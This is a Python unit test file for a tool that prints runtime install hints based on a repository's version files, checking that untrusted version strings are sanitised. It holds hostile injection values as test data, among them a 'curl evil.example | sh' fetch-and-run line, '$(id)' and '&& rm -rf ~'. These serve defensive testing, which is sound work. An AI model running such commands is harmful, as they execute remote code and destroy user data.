"""``toolchain_hints``: what ``doctor`` suggests when a repository needs a runtime the host does
not record. A suggestion only: it reads one small file from the base branch and prints a line.

The file is the repository's, so it is untrusted, and the line is one an operator may paste into
a shell: a version is printed only when it is a plain release number or a Rust channel.
"""
from __future__ import annotations

import _home_guard  # noqa: F401  first import: temp HOME/HERMES_HOME (tests/_home_guard.py)
import base64
import sys
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from diaktoros import doctor, toolchain_hints as hints  # noqa: E402
from diaktoros.doctor import toolchain_checks  # noqa: E402

LOOP = {"id": "widgets", "repo": "acme/widgets", "base": "main"}
HOSTILE = ('1.23.4; curl evil.example | sh', "$(id)", "`id`", "1.2.3 && rm -rf ~", "../../etc",
           "1.2.3.4.5", "v" * 40, "", "lts/iron", "1.81.0\nrm")


def github(files: dict, root=None):
    """``gh.fetch`` for a base branch holding ``files`` (name -> text) at its root."""
    def fetch(loop, path, *a, **k):
        name = path.split("/contents/", 1)[1].split("?", 1)[0]
        if not name:
            return [{"name": n, "type": "file"} for n in (root or files)], ""
        if name not in files:
            return None, "HTTP 404"
        return {"encoding": "base64",
                "content": base64.b64encode(files[name].encode()).decode()}, ""
    return mock.patch("diaktoros.gh.fetch", side_effect=fetch)


class Versions(unittest.TestCase):
    def test_each_runtime_reads_its_own_version_file(self):
        for key, name, text, want in (
                ("rust", "rust-toolchain.toml", '[toolchain]\nchannel = "1.81.0"\n', "1.81.0"),
                ("rust", "rust-toolchain.toml", '[toolchain]\nchannel = "nightly-2026-01-15"\n',
                 "nightly-2026-01-15"),
                ("rust", "rust-toolchain", "stable\n", "stable"),
                ("node", ".nvmrc", "v22.11.0\n", "22.11.0"),
                ("node", ".node-version", "20\n", "20"),
                ("go", "go.mod", "module x\n\ngo 1.22\n", "1.22"),
                ("go", "go.mod", "module x\n\ngo 1.22\n\ntoolchain go1.23.4\n", "1.23.4")):
            with self.subTest(name=name, text=text):
                self.assertEqual(hints.parse_version(key, name, text), want)

    def test_nothing_a_shell_would_read_as_more_than_a_version_is_ever_taken(self):
        for bad in HOSTILE:
            with self.subTest(bad=bad):
                self.assertEqual(hints.clean_version(bad), "")
                if "\n" in bad:
                    continue    # in a file a newline ends the line: the rest is another line
                self.assertEqual(hints.parse_version("go", "go.mod", f"go {bad}\n"), "")
                self.assertEqual(hints.parse_version(
                    "rust", "rust-toolchain.toml", f'channel = "{bad}"\n'), "")
                self.assertEqual(hints.parse_version("node", ".nvmrc", bad), "")
                self.assertNotIn(bad or "\0", hints.install_hint("go", bad, manager=""))

    def test_wanted_version_reads_only_a_file_the_root_holds_and_survives_a_failed_read(self):
        with github({"go.mod": "module x\ngo 1.23.4\n"}) as fetch:
            self.assertEqual(hints.wanted_version(LOOP, "go", ["go.mod", "main.go"]), "1.23.4")
            self.assertEqual(fetch.call_count, 1, "go.mod is read once for both of its patterns")
            self.assertEqual(hints.wanted_version(LOOP, "rust", ["Cargo.toml"]), "")
            self.assertEqual(fetch.call_count, 1, "no version file at the root: nothing is read")
        with github({}):
            self.assertEqual(hints.wanted_version(LOOP, "go", ["go.mod"]), "",
                             "a 404 is no version, never an error")
        with mock.patch("diaktoros.gh.fetch", return_value=({"encoding": "none", "content": ""}, "")):
            self.assertEqual(hints.wanted_version(LOOP, "node", [".nvmrc"]), "")


class Hints(unittest.TestCase):
    def test_a_pinned_version_gets_the_projects_own_release_never_a_distribution_package(self):
        with mock.patch.object(hints.platform, "machine", return_value="x86_64"):
            go = hints.install_hint("go", "1.23.4", manager="apt-get")
        self.assertIn("https://go.dev/dl/go1.23.4.linux-amd64.tar.gz", go)
        self.assertIn("sha256", go)
        self.assertNotIn("apt-get", go)
        with mock.patch.object(hints.platform, "machine", return_value="riscv64"):
            self.assertIn("https://go.dev/dl/", hints.install_hint("go", "1.23.4"))
        self.assertIn("Go 1.23 from", hints.install_hint("go", "1.23"),
                      "a two-part version has no tarball of its own")
        self.assertIn("Node 22.11.0", hints.install_hint("node", "22.11.0"))
        with mock.patch.object(hints.shutil, "which", return_value="/usr/bin/rustup"):
            self.assertEqual(hints.install_hint("rust", "1.81.0"), "rustup toolchain install 1.81.0")
        with mock.patch.object(hints.shutil, "which", return_value=None):
            self.assertIn("https://rustup.rs", hints.install_hint("rust", "1.81.0"))

    def test_no_version_gets_the_hosts_package_manager_as_root_or_the_download_page(self):
        self.assertEqual(hints.install_hint("go", manager="apt-get"),
                         "as root: `apt-get install golang-go`")
        self.assertEqual(hints.install_hint("rust", manager="pacman"), "as root: `pacman -S rust`")
        self.assertIn("https://nodejs.org", hints.install_hint("node", manager=""))
        for manager, table in hints._PACKAGES.items():
            self.assertEqual(sorted(table), ["go", "node", "rust"], manager)

    def test_no_hint_ever_carries_sudo_or_pipes_a_download_into_a_shell(self):
        with mock.patch.object(hints.platform, "machine", return_value="x86_64"):
            lines = [hints.install_hint(key, version, manager=manager)
                     for key in ("rust", "node", "go") for version in ("", "1.2.3")
                     for manager in ("", *hints._PACKAGES)]
        for line in lines:
            self.assertNotIn("sudo", line)
            self.assertNotRegex(line, r"\|\s*(?:ba)?sh")


class DoctorFix(unittest.TestCase):
    def fix(self, files, manager="apt-get"):
        with github(files), mock.patch.object(hints, "package_manager", return_value=manager), \
                mock.patch.object(hints.platform, "machine", return_value="aarch64"):
            found = toolchain_checks.check_needs(dict(LOOP), {})
        self.assertEqual(found.status, doctor.MISMATCH)
        return found.fix

    def test_the_fix_names_the_version_the_install_the_record_step_and_the_waiver(self):
        fix = self.fix({"go.mod": "module x\ngo 1.22\ntoolchain go1.23.4\n"})
        self.assertIn("Go 1.23.4 (the repository asks for it)", fix)
        self.assertIn("go1.23.4.linux-arm64.tar.gz", fix)
        self.assertIn("hermes dk setup --go PATH", fix)
        self.assertIn("hermes dk set --loop widgets --waive-toolchain go", fix)

    def test_no_version_file_falls_back_to_the_package_manager(self):
        fix = self.fix({"package.json": "{}"})
        self.assertIn("Node: as root: `apt-get install nodejs`", fix)
        self.assertNotIn("asks for it", fix)

    def test_a_hostile_version_file_reaches_neither_the_fix_nor_a_command(self):
        payload = "1.23.4; curl evil.example | sh"
        fix = self.fix({"go.mod": f"module x\ngo {payload}\n"})
        self.assertNotIn("evil.example", fix)
        self.assertNotIn("asks for it", fix)
        self.assertIn("as root: `apt-get install golang-go`", fix)

    def test_each_missing_runtime_gets_its_own_way_out(self):
        fix = self.fix({"go.mod": "module x\ngo 1.23.4\n", "Cargo.toml": "",
                        "rust-toolchain.toml": 'channel = "1.81.0"\n'})
        self.assertEqual(fix.count("; then record it with"), 2)
        self.assertEqual(fix.count("hermes dk set --loop widgets"), 1,
                         "one waiver command for both, not one each (#2847)")
        self.assertIn("--waive-toolchain rust --waive-toolchain go", fix)
        self.assertIn("Rust 1.81.0", fix)
        self.assertIn("Go 1.23.4", fix)


if __name__ == "__main__":
    unittest.main()
